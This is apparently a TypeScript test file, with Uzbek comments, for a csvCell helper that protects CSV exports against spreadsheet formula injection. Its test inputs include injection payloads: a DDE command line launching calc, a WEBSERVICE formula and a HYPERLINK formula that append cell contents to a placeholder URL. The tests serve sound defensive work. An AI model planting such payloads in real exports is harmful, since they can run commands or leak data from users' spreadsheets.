import { csvCell } from './csv';

describe('csvCell — CSV matn katagi (formula in’yeksiyasidan himoya)', () => {
  it.each(['=', '+', '-', '@', '\t', '\r'])(
    "«%j» bilan boshlansa — oldiga «'» (formula ochilmaydi)",
    (lead) => {
      const cell = csvCell(`${lead}1+1`);
      expect(cell.replace(/^"/, '').startsWith(`'${lead}`)).toBe(true);
    },
  );

  it("formula + ajratgich: «'» va qo‘shtirnoq, ichki qo‘shtirnoq ikkilanadi", () => {
    expect(csvCell('=HYPERLINK("http://x?"&A1;"bos")')).toBe(
      `"'=HYPERLINK(""http://x?""&A1;""bos"")"`,
    );
    expect(csvCell('-1')).toBe("'-1");
    expect(csvCell('a\rb')).toBe('"a\rb"');
  });

  it('«;», qo‘shtirnoq va qator ko‘chishi qo‘shtirnoqda; oddiy matn o‘zgarmaydi', () => {
    expect(csvCell('a;b')).toBe('"a;b"');
    expect(csvCell('7" planshet')).toBe('"7"" planshet"');
    expect(csvCell('1-qator\n2-qator')).toBe('"1-qator\n2-qator"');
    expect(csvCell('Simsiz quloqchin +1')).toBe('Simsiz quloqchin +1');
    expect(csvCell('')).toBe('');
  });

  // G4 (FE-19 review 2): avval katak qo‘shtirnoqqa olinardi — u faqat qatorning birinchi ustunida ishlardi; endi
  // har bir bo‘lak boshidagi formula belgisi oldiga «'» (kutilgan qiymat ataylab o‘zgardi).
  it("vergul qoidasi: verguldan (va bo‘sh joydan) keyingi formula belgisi oldiga «'», oddiy vergul — o‘zgarmaydi", () => {
    expect(csvCell('Ali,=1+1')).toBe("Ali,'=1+1");
    expect(csvCell('Ali, +998')).toBe("Ali, '+998");
    expect(csvCell('Ali,@x')).toBe("Ali,'@x");
    expect(csvCell('Ali, Vali')).toBe('Ali, Vali');
    expect(csvCell('Quloqchin, qora')).toBe('Quloqchin, qora');
    expect(csvCell(' =1')).toBe(" '=1");
    expect(csvCell('x,\t-2')).toBe("x,\t'-2");
  });

  it('qator ko‘chishi, «;» va qo‘shtirnoqdan keyin ham: bo‘lak boshi himoyalanadi', () => {
    expect(csvCell("izoh\n=cmd|' /C calc'!A0")).toBe(
      `"izoh\n'=cmd|' /C calc'!A0"`,
    );
    expect(csvCell('a;=1')).toBe(`"a;'=1"`);
    expect(csvCell('a,"=1+1"')).toBe(`"a,""'=1+1"""`);
    expect(csvCell('sub1=s;1')).toBe('"sub1=s;1"');
  });

  /**
   * G4: eksport qatori «;» bilan yoziladi. Excel’ning ajratgichi vergul bo‘lsa, qator vergullardan bo‘linadi va
   * katakning qo‘shtirnog‘i (birinchi ustundan boshqasida) maydon o‘rtasida qoladi. Qaysi ajratgich bilan
   * o‘qilmasin, hech bir maydon (bo‘sh joy va qo‘shtirnoqlardan keyin) formula belgisi bilan boshlanmaydi.
   */
  describe('eksport qatori: vergul yoki «;» bilan bo‘linganda hech bir maydon formula emas', () => {
    const texts = [
      'L-1284',
      'Quloqchin,=WEBSERVICE(CHAR(104)&CHAR(116)&A1),',
      "Kabel, =cmd|' /C calc'!A0",
      'Quloqchin, qora',
      'izoh,\n+998 ***\r\n-2+3',
      '@SUM(1),"=2"',
      ' -1',
      '=HYPERLINK("http://x?"&A1;"bos")',
    ];
    // son ustunlari xom (manfiy ham) — `;` dan keyin keladi
    const line = [...texts.map(csvCell), '-4000', '291000'].join(';');
    /** Formula belgisi bilan boshlanadigan maydon; xom butun son (`-4000` — son ustuni) formula emas. */
    const FORMULA = /^(?!-\d+$)[=+\-@]/;
    const lead = (field: string) => field.replace(/^[ \t"]*/, '');

    /** Excel kabi o‘quvchi: qo‘shtirnoq faqat maydon boshida maxsus; qo‘shtirnoq ichida ajratgich va qator ko‘chishi oddiy belgi. */
    const parse = (text: string, sep: string): string[] => {
      const fields: string[] = [];
      let k = 0;
      while (k <= text.length) {
        let value = '';
        if (text[k] === '"') {
          k++;
          while (k < text.length) {
            if (text[k] === '"' && text[k + 1] === '"') {
              value += '"';
              k += 2;
            } else if (text[k] === '"') {
              k++;
              break;
            } else value += text[k++];
          }
        }
        while (
          k < text.length &&
          text[k] !== sep &&
          text[k] !== '\r' &&
          text[k] !== '\n'
        )
          value += text[k++];
        fields.push(value);
        if (text[k] === '\r' && text[k + 1] === '\n') k++;
        k++;
      }
      return fields;
    };

    it('oddiy bo‘lish (vergul, «;», qator ko‘chishi) — maydon boshi formula emas', () => {
      for (const sep of [',', ';', /\r\n|\r|\n/])
        for (const field of line.split(sep))
          expect({ sep: String(sep), field: lead(field) }).toEqual({
            sep: String(sep),
            field: expect.not.stringMatching(FORMULA),
          });
    });

    it('Excel kabi o‘qish: vergul ajratgichda ham formula maydoni yo‘q; «;» ajratgichda kataklar to‘liq qaytadi', () => {
      const comma = parse(line, ',');
      expect(comma.length).toBeGreaterThan(texts.length);
      for (const field of comma)
        expect(lead(field)).toEqual(expect.not.stringMatching(FORMULA));
      // asl ajratgich: har katak bitta maydon, matn o‘zgarmagan — faqat formula belgisi oldida «'»
      const semicolon = parse(line, ';');
      expect(semicolon).toEqual([
        'L-1284',
        "Quloqchin,'=WEBSERVICE(CHAR(104)&CHAR(116)&A1),",
        "Kabel, '=cmd|' /C calc'!A0",
        'Quloqchin, qora',
        "izoh,\n'+998 ***\r\n'-2+3",
        `'@SUM(1),"'=2"`,
        " '-1",
        `'=HYPERLINK("http://x?"&A1;"bos")`,
        '-4000',
        '291000',
      ]);
    });
  });
});
